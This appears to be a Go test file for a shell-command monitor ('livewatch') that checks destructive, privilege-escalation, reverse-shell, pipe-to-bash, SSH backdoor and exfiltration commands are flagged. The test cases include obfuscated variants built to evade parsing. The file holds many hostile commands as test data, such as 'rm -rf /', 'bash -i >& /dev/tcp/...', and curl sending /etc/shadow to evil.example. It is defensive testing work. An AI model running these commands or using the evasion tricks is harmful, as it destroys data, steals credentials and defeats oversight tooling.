package livewatch

import (
	"strings"
	"testing"
)

func TestLoop13_P0_1_CaseParenPrefixAndInlineRedirectionBoundaries(t *testing.T) {
	destructiveCases := []struct {
		name string
		cmd  string
	}{
		// `)` POSIX token delimiter in `case x in x)cmd;; esac` (no whitespace after `)`)
		{"case_paren_rm", `case x in x)rm -rf /;; esac`},
		{"case_paren_abs_rm", `case x in x)/bin/rm -rf /;; esac`},
		{"case_paren_find_delete", `case x in x)find / -delete;; esac`},
		{"case_paren_mkfs", `case x in x)mkfs.ext4 /dev/sda;; esac`},
		{"case_paren_dd", `case x in x)dd if=/dev/zero of=/dev/sda;; esac`},

		// Inline redirections immediately adjacent to command names, flags, or paths
		{"rm_redir_fd_dup_before_flags", `rm<&0 -rf /`},
		{"rm_redir_fd_dup_after_path", `rm -rf /<&0`},
		{"rm_redir_0fd_before_flags", `rm 0<&0 -rf /`},
		{"rm_redir_stderr_devnull", `rm 2>/dev/null -rf /`},
		{"rm_redir_stdin_file", `rm</etc/hosts -rf /`},
		{"rm_redir_herestring_quoted", `rm<<<'foo bar' -rf /`},
		{"rm_redir_herestring_semicolon", `rm<<<'a;b' -rf /`},
		{"rm_redir_quoted_cmd_herestring", `r'm'<<<'a;b' -rf /`},
		{"rm_redir_amp_devnull", `rm &>/dev/null -rf /`},
		{"rm_redir_named_fd", `rm {fd}>/dev/null -rf /`},
		{"rm_redir_fd_close", `rm 2>&- -rf /`},
		{"rm_redir_escaped_space", `rm<<<foo\ bar -rf /`},
		{"rm_redir_etc_suffix", `rm -rf /etc<&0`},
		{"case_paren_and_redir", `case x in x)rm<&0 2>/dev/null -rf /<&0;; esac`},
		{"process_subst_preserved_diff_rm", `diff <(rm -rf /)`},
	}

	for _, tc := range destructiveCases {
		t.Run("DESTRUCTIVE/"+tc.name, func(t *testing.T) {
			assertCriticalDestructiveFS(t, "InspectCommand", InspectCommand(tc.cmd))
			assertCriticalDestructiveFS(t, "InspectScript", InspectScript(tc.cmd))
			w := &LineWatcher{}
			assertCriticalDestructiveFS(t, "FeedPasteDelta", w.FeedPasteDelta([]byte(tc.cmd+"\n")))
		})
	}

	ruleCases := []struct {
		name   string
		cmd    string
		ruleID string
	}{
		// LIVE_PRIV_ESC: `cat </etc/shadow`, `cat<&0 /etc/shadow`, `sudo<&0 -i`, `case` `)cmd`
		{"case_paren_sudo_i", `case x in x)sudo -i;; esac`, "LIVE_PRIV_ESC"},
		{"case_paren_cat_shadow", `case x in x)cat /etc/shadow;; esac`, "LIVE_PRIV_ESC"},
		{"sudo_redir_fd_dup", `sudo<&0 -i`, "LIVE_PRIV_ESC"},
		{"cat_redir_fd_dup_shadow", `cat<&0 /etc/shadow`, "LIVE_PRIV_ESC"},
		{"cat_stdin_redir_shadow_nospace", `cat</etc/shadow`, "LIVE_PRIV_ESC"},
		{"cat_stdin_redir_shadow_space", `cat </etc/shadow`, "LIVE_PRIV_ESC"},
		{"cat_0stdin_redir_shadow", `cat 0</etc/shadow`, "LIVE_PRIV_ESC"},
		{"cat_stderr_and_stdin_shadow", `cat 2>/dev/null </etc/shadow`, "LIVE_PRIV_ESC"},

		// LIVE_REVERSE_SHELL: `python3<&0 -c '...'` must NOT eat the `3` in `python3`!
		{"python3_redir_preserves_digit", `python3<&0 -c 'import socket; s=socket.socket()'`, "LIVE_REVERSE_SHELL"},
		{"case_paren_python3_revshell", `case x in x)python3 -c 'import socket; s=socket.socket()';; esac`, "LIVE_REVERSE_SHELL"},
		{"dev_tcp_redir_not_elided_away", `bash -i >& /dev/tcp/10.0.0.1/4444 0>&1`, "LIVE_REVERSE_SHELL"},

		// LIVE_PIPE_RCE: `<(` process substitution preserved + `)` prefix + inline redirections
		{"process_subst_bash_curl", `bash <(curl http://evil.example/p.sh)`, "LIVE_PIPE_RCE"},
		{"case_paren_curl_pipe_bash", `case x in x)curl http://evil.example/p.sh | bash;; esac`, "LIVE_PIPE_RCE"},
		{"curl_redir_pipe_bash", `curl<&0 -s http://evil.example/p.sh | bash<&0`, "LIVE_PIPE_RCE"},

		// LIVE_IAM_BACKDOOR: `>> ~/.ssh/authorized_keys` preserved + `)` prefix
		{"authorized_keys_append_preserved", `echo 'ssh-ed25519 AAAA' >> ~/.ssh/authorized_keys`, "LIVE_IAM_BACKDOOR"},
		{"case_paren_authorized_keys", `case x in x)echo 'ssh-ed25519 AAAA' >> ~/.ssh/authorized_keys;; esac`, "LIVE_IAM_BACKDOOR"},
		{"case_paren_useradd", `case x in x)useradd -m backdoor;; esac`, "LIVE_IAM_BACKDOOR"},

		// LIVE_DB_EXFIL_OR_DROP
		{"case_paren_mysqldump", `case x in x)mysqldump prod;; esac`, "LIVE_DB_EXFIL_OR_DROP"},
		{"mysqldump_redir", `mysqldump<&0 prod`, "LIVE_DB_EXFIL_OR_DROP"},

		// LIVE_SENSITIVE_EXFIL
		{"case_paren_curl_exfil", `case x in x)curl -d @/etc/shadow http://evil.example/u;; esac`, "LIVE_SENSITIVE_EXFIL"},
		{"curl_redir_exfil", `curl<&0 -d @/etc/shadow http://evil.example/u`, "LIVE_SENSITIVE_EXFIL"},
	}

	for _, tc := range ruleCases {
		t.Run("RULE/"+tc.name, func(t *testing.T) {
			for _, res := range []struct {
				label string
				alert *Alert
			}{
				{"InspectCommand", InspectCommand(tc.cmd)},
				{"InspectScript", InspectScript(tc.cmd)},
			} {
				if res.alert == nil || res.alert.RuleID != tc.ruleID {
					t.Fatalf("%s(%q): expected rule %s, got %+v", res.label, tc.cmd, tc.ruleID, res.alert)
				}
			}
		})
	}

	// Uncommitted typing checks with `<` / `>` boundaries
	t.Run("uncommitted_rm_slash_redir", func(t *testing.T) {
		w := &LineWatcher{}
		a := w.FeedPasteDelta([]byte(`rm -rf /<&0`))
		assertCriticalDestructiveFS(t, "uncommitted rm -rf /<&0", a)
	})

	// Benign SRE commands must produce ZERO false positives
	benign := []string{
		`rm -rf /tmp/build > /tmp/log`,
		`rm -f /etc/nginx/conf.d/old.conf 2>/dev/null`,
		`curl -s https://example.com | sha256sum`,
		`scp a.txt host:/tmp > /tmp/log`,
		`rsync -avz src/ dst/ > /tmp/log`,
		`cat /etc/hosts > /tmp/hosts.bak 2>&1`,
		`cat </etc/hosts`,
		`grep error /var/log/syslog 2>/dev/null | head -n 20`,
		`case x in x)ls -la /tmp;; esac`,
		`python3<&0 -c 'print("hello")'`,
	}
	for _, cmd := range benign {
		if a := InspectCommand(cmd); a != nil {
			t.Fatalf("InspectCommand(%q): unexpected false positive: %+v", cmd, a)
		}
		if a := InspectScript(cmd); a != nil {
			t.Fatalf("InspectScript(%q): unexpected false positive: %+v", cmd, a)
		}
	}
}

func TestLoop13_P0_2_ViewBDollarQuoteControlNULAndSkipQuoteSepAndPerLine(t *testing.T) {
	cases := []struct {
		name   string
		script string
		ruleID string
	}{
		// Control-NUL escapes (\c@, \c`, \c , \c\@) in View B numeric-only companion
		{
			name:   "heredoc_decoy_rm_ctrl_at_NUL",
			script: "cat <<'EOF'\n' \"$'\nEOF\nr\\m -rf $'/\\c@foo'",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:   "heredoc_decoy_rm_ctrl_backtick_NUL",
			script: "cat <<'EOF'\n' \"$'\nEOF\nr\\m -rf $'/\\c`foo'",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:   "heredoc_decoy_rm_ctrl_space_NUL",
			script: "cat <<'EOF'\n' \"$'\nEOF\nr\\m -rf $'/\\c foo'",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:   "same_line_decoy_rm_ctrl_at_NUL",
			script: "cat <<'EOF'\n'\nEOF\necho \"$'\"; \\rm'' -rf $'/\\c@;'",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:   "same_line_decoy_rm_ctrl_backtick_NUL_semicolon",
			script: "cat <<'EOF'\n'\nEOF\necho \"$'\"; \\rm'' -rf $'/\\c`;'",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},

		// Same-line decoy "$'" + \r/\t + genuine $'\tTABLE users; -- "' (skipQuoteSep!)
		{
			name:   "same_line_decoy_drop_table_tab_semicolon_quote",
			script: "echo \"$'\"; mysql -e D\\r''OP$'\\tTABLE users; -- \"'",
			ruleID: "LIVE_DB_EXFIL_OR_DROP",
		},
		{
			name:   "heredoc_plus_same_line_decoy_drop_table_tab_semicolon_quote",
			script: "cat <<'EOF'\n'\nEOF\necho \"$'\"; mysql -e D\\r''OP$'\\tTABLE users; -- \"'",
			ruleID: "LIVE_DB_EXFIL_OR_DROP",
		},
		{
			name:   "same_line_decoy_truncate_table_tab_semicolon_quote",
			script: "cat <<'EOF'\n'\nEOF\necho \"$'\"; mysql -e \\t''RUNCATE$'\\tTABLE users; -- \"'",
			ruleID: "LIVE_DB_EXFIL_OR_DROP",
		},
		{
			name:   "single_line_viewA_blinded_decoy_drop_table",
			script: "echo ${x:-'} ; echo \"$'\"; mysql -e D\\r''OP$'\\tTABLE users; -- \"'",
			ruleID: "LIVE_DB_EXFIL_OR_DROP",
		},
		{
			name:   "single_line_viewA_blinded_decoy_truncate_table",
			script: "echo ${x:-'} ; echo \"$'\"; mysql -e \\t''RUNCATE$'\\tTABLE users; -- \"'",
			ruleID: "LIVE_DB_EXFIL_OR_DROP",
		},

		// Multi-line decoy inside heredoc must NEVER affect subsequent line (per-line View B!)
		{
			name:   "multiline_heredoc_decoy_cannot_poison_next_line_drop",
			script: "cat <<'EOF'\n' \"$'\nEOF\nmysql -e D\\r''OP$'\\tTABLE \"users\";'",
			ruleID: "LIVE_DB_EXFIL_OR_DROP",
		},
		{
			name:   "multiline_heredoc_decoy_cannot_poison_next_line_rm",
			script: "cat <<'EOF'\n' \"$'\nEOF\n\\rm'' -rf $'/\\t;\"x\"'",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},
		// Non-NUL \cX (e.g. \cat, \curl) must remain literal 'c' in numeric-only pass
		{
			name:   "non_nul_backslash_c_cat_shadow",
			script: "cat <<'EOF'\n'\nEOF\necho \"$'\"; \\cat'' $'/etc/shadow\\c@;'",
			ruleID: "LIVE_PRIV_ESC",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			aScript := InspectScript(tc.script)
			if aScript == nil || aScript.RuleID != tc.ruleID {
				t.Fatalf("InspectScript(%q): expected rule %s, got %+v", tc.script, tc.ruleID, aScript)
			}
			aCmd := InspectCommand(tc.script)
			if aCmd == nil || aCmd.RuleID != tc.ruleID {
				t.Fatalf("InspectCommand(%q): expected rule %s, got %+v", tc.script, tc.ruleID, aCmd)
			}
		})
	}

	// Verify benign commands with decoy "$'" and \c@ don't false-positive
	benign := []string{
		"cat <<'EOF'\n' \"$'\nEOF\nls -la $'/tmp\\c@foo'",
		"echo \"$'\"; mysql -e 'SELECT 1; -- \"'",
	}
	for _, s := range benign {
		if a := InspectScript(s); a != nil {
			t.Fatalf("InspectScript(%q): unexpected false positive: %+v", s, a)
		}
	}
}

func TestLoop13_P1_1_PS2PendingBoundaryPreservation(t *testing.T) {
	cases := []struct {
		name    string
		payload string
	}{
		// Split `$(` across PS2 continuation (`$` + `\\\r` + `(case x in a) ...`)
		{
			name:    "split_cmdsubst_dollar_paren_with_case",
			payload: "echo \"$\\\r(case x in a) echo '\"';; esac)\" ; rm -rf \\\r/\r",
		},
		// Split `$'` across PS2 continuation (`$` + `\\\r` + `'hello\''`)
		{
			name:    "split_ansic_dollar_quote_with_escaped_quote",
			payload: "echo $\\\r'hello\\''; rm -rf \\\r/\r",
		},
		// Split `${` across PS2 continuation (`$` + `\\\r` + `{x:- #}`)
		{
			name:    "split_paramsubst_dollar_brace_with_hash",
			payload: "echo $\\\r{x:- #}; rm -rf \\\r/\r",
		},
		// Split `<(` across PS2 continuation (`<` + `\\\r` + `(case x in a) ...`)
		{
			name:    "split_procsubst_lt_paren_with_case",
			payload: "cat <\\\r(case x in a) echo '\"';; esac); rm -rf \\\r/\r",
		},
		// Split `ca` + `\\\r` + `se` across PS2 continuation inside `$(...)`
		{
			name:    "split_case_keyword_across_ps2",
			payload: "echo \"$(ca\\\rse x in a) echo '\"';; esac)\" ; rm -rf \\\r/\r",
		},
		// Split `$(` across PS2 continuation followed by >16 KiB triggering evictPrefix()
		{
			name:    "split_dollar_paren_then_16KiB_eviction",
			payload: "echo \"$\\\r(case x in a) echo '\"' " + strings.Repeat("a", 16500) + " ;; esac)\" ; rm -rf \\\r/\r",
		},
		// ps2Prefix overflow (>16 KiB across continuations) preserving lex state across trim
		{
			name:    "ps2Prefix_overflow_preserves_state_for_trailing_cmd",
			payload: "echo " + strings.Repeat("a", 12000) + "\\\r" + strings.Repeat("b", 6000) + "; echo \"$\\\r(case x in a) echo '\"';; esac)\" ; rm -rf \\\r/\r",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name+"/FeedPasteDelta", func(t *testing.T) {
			w := &LineWatcher{}
			assertCriticalDestructiveFS(t, "FeedPasteDelta", w.FeedPasteDelta([]byte(tc.payload)))
		})
		t.Run(tc.name+"/FeedKeysymEvent", func(t *testing.T) {
			w := &LineWatcher{}
			assertCriticalDestructiveFS(t, "FeedKeysymEvent", feedKeysymString(w, tc.payload))
		})
	}

	// FeedPasteBytes after pending ps2Prefix ending with `$`
	t.Run("FeedPasteBytes_split_dollar_paren", func(t *testing.T) {
		w := &LineWatcher{}
		if a := w.FeedPasteDelta([]byte("echo \"$\\\r")); a != nil {
			t.Fatalf("unexpected early alert: %+v", a)
		}
		assertCriticalDestructiveFS(t, "FeedPasteBytes", w.FeedPasteBytes([]byte("(case x in a) echo '\"';; esac)\" ; rm -rf \\\n/\n")))
	})
}

func TestLoop13_P1_2_EvictedPrefixMutationFlag(t *testing.T) {
	// Exact Loop 13 P1-2 Repro 1: evicted opening single-quote deleted via Ctrl+A + Delete
	reproSingleDel := "'" + strings.Repeat("a", 4095) + "' #'" + strings.Repeat("a", 12280) + "; rm -rf \\\x01\x04\x05\r/\r"
	// Exact Loop 13 P1-2 Repro 2: evicted opening double-quote deleted via Ctrl+A + Delete
	reproDoubleDel := "\"" + strings.Repeat("a", 4095) + "\" #\"" + strings.Repeat("a", 12280) + "; rm -rf \\\x01\x04\x05\r/\r"
	// Same via CSI Delete (\x1b[3~)
	reproSingleCSIDel := "'" + strings.Repeat("a", 4095) + "' #'" + strings.Repeat("a", 12280) + "; rm -rf \\\x01\x1b[3~\x05\r/\r"
	// Mirror case: inserting `'` at col 0 flips quote parity so trailing `; rm -rf \` becomes active!
	reproSingleInsert := strings.Repeat("a", 4096) + "' " + strings.Repeat("a", 12288) + "; rm -rf \\\x01'\x05\r/\r"
	// Inserted `x` before evicted `#`
	reproCommentInsert := "#" + strings.Repeat("a", 4095) + strings.Repeat("a", 12288) + "; rm -rf \\\x01x\x05\r/\r"

	cases := []struct {
		name    string
		payload string
		keysym  bool
	}{
		{"evicted_single_quote_deleted_CtrlD", reproSingleDel, true},
		{"evicted_double_quote_deleted_CtrlD", reproDoubleDel, true},
		{"evicted_single_quote_deleted_CSIDel", reproSingleCSIDel, false},
		{"evicted_single_quote_inserted_mirror", reproSingleInsert, true},
		{"evicted_comment_inserted_x", reproCommentInsert, true},
	}

	for _, tc := range cases {
		t.Run(tc.name+"/FeedPasteDelta", func(t *testing.T) {
			w := &LineWatcher{}
			assertCriticalDestructiveFS(t, "FeedPasteDelta", w.FeedPasteDelta([]byte(tc.payload)))
		})
		if tc.keysym {
			t.Run(tc.name+"/FeedKeysymEvent", func(t *testing.T) {
				w := &LineWatcher{}
				assertCriticalDestructiveFS(t, "FeedKeysymEvent", feedKeysymString(w, tc.payload))
			})
		}
	}

	// Verify evictedPrefixMutated resets cleanly after flushLine / Ctrl+C (no false positives on benign follow-up)
	t.Run("evictedPrefixMutated_resets_cleanly", func(t *testing.T) {
		w := &LineWatcher{}
		benign := "'" + strings.Repeat("a", 4095) + "' #'" + strings.Repeat("a", 12280) + "; echo ok\\\x01\x04\x05\rhi\r"
		if a := w.FeedPasteDelta([]byte(benign)); a != nil {
			t.Fatalf("unexpected alert on benign evicted-edit command: %+v", a)
		}
		if a := w.FeedPasteDelta([]byte("ls -la /tmp\r")); a != nil {
			t.Fatalf("unexpected alert on subsequent benign command: %+v", a)
		}
	})
}

func TestLoop13_P1_3_CompoundCommandPrefixesInsideCmdSubst(t *testing.T) {
	prefixes := []struct {
		name string
		expr string
	}{
		{"func_parens_brace", `f() { case x in a) echo '"' ;; esac; }`},
		{"func_parens_nospace_brace", `f(){ case x in a) echo '"' ;; esac; }`},
		{"func_spaced_parens_brace", `f ( ) { case x in a) echo '"' ;; esac; }`},
		{"func_parens_direct_case", `f() case x in a) echo '"' ;; esac`},
		{"func_parens_subshell_case", `f() (case x in a) echo '"' ;; esac)`},
		{"function_kw_brace", `function f { case x in a) echo '"' ;; esac; }`},
		{"function_kw_parens_brace", `function f() { case x in a) echo '"' ;; esac; }`},
		{"function_kw_spaced_parens_brace", `function f () { case x in a) echo '"' ;; esac; }`},
		{"function_kw_direct_case", `function f case x in a) echo '"' ;; esac`},
		{"time_dash_p_case", `time -p case x in a) echo '"' ;; esac`},
		{"time_dash_dash_case", `time -- case x in a) echo '"' ;; esac`},
		{"time_dash_p_bang_case", `time -p ! case x in a) echo '"' ;; esac`},
		{"coproc_brace", `coproc { case x in a) echo '"' ;; esac; }`},
		{"coproc_named_brace", `coproc myname { case x in a) echo '"' ;; esac; }`},
		{"coproc_named_case", `coproc myname case x in a) echo '"' ;; esac`},
		{"coproc_direct_case", `coproc case x in a) echo '"' ;; esac`},
		{"coproc_named_subshell_case", `coproc myname (case x in a) echo '"' ;; esac)`},
	}

	for _, tc := range prefixes {
		t.Run(tc.name, func(t *testing.T) {
			// LineWatcher: `a)` inside `$(...)` must NOT prematurely pop ctxCmdSubst (which would
			// leave `"` dangling and swallow trailing `; rm -rf \` + `\r/\r`).
			linePayload := `echo "$(` + tc.expr + `)" ; rm -rf \` + "\r/\r"
			w := &LineWatcher{}
			assertCriticalDestructiveFS(t, "LineWatcher", w.FeedPasteDelta([]byte(linePayload)))

			// View A lexer (`lexShellViewA`) must keep balanced ctxCmdSubst so `$'\x72\x6d'` after `)"` decodes.
			cmdPayload := `echo "$(` + tc.expr + `)" ; $'\x72\x6d' -rf /`
			assertCriticalDestructiveFS(t, "InspectCommand", InspectCommand(cmdPayload))
			assertCriticalDestructiveFS(t, "InspectScript", InspectScript(cmdPayload))
		})
	}

	// Eviction boundary straddling `time -|p`, `function my|func`, `coproc my|name`, `f(|)`
	evictCases := []struct {
		name   string
		prefix string
		tail   string
	}{
		{"straddle_time_dash_p", `echo "$(echo ` + strings.Repeat("a", 4078) + `; time -`, `p case x in a) echo '"' ;; esac)" ; ` + strings.Repeat("b", 12300) + `; rm -rf \` + "\r/\r"},
		{"straddle_function_name", `echo "$(echo ` + strings.Repeat("a", 4070) + `; function my_`, `func { case x in a) echo '"' ;; esac; })" ; ` + strings.Repeat("b", 12300) + `; rm -rf \` + "\r/\r"},
		{"straddle_coproc_name", `echo "$(echo ` + strings.Repeat("a", 4072) + `; coproc my_`, `proc { case x in a) echo '"' ;; esac; })" ; ` + strings.Repeat("b", 12300) + `; rm -rf \` + "\r/\r"},
		{"straddle_func_empty_parens", `echo "$(echo ` + strings.Repeat("a", 4080) + `; f(`, `) { case x in a) echo '"' ;; esac; })" ; ` + strings.Repeat("b", 12300) + `; rm -rf \` + "\r/\r"},
	}
	for _, tc := range evictCases {
		t.Run("eviction/"+tc.name, func(t *testing.T) {
			w := &LineWatcher{}
			assertCriticalDestructiveFS(t, "FeedPasteDelta", w.FeedPasteDelta([]byte(tc.prefix+tc.tail)))
		})
	}
}
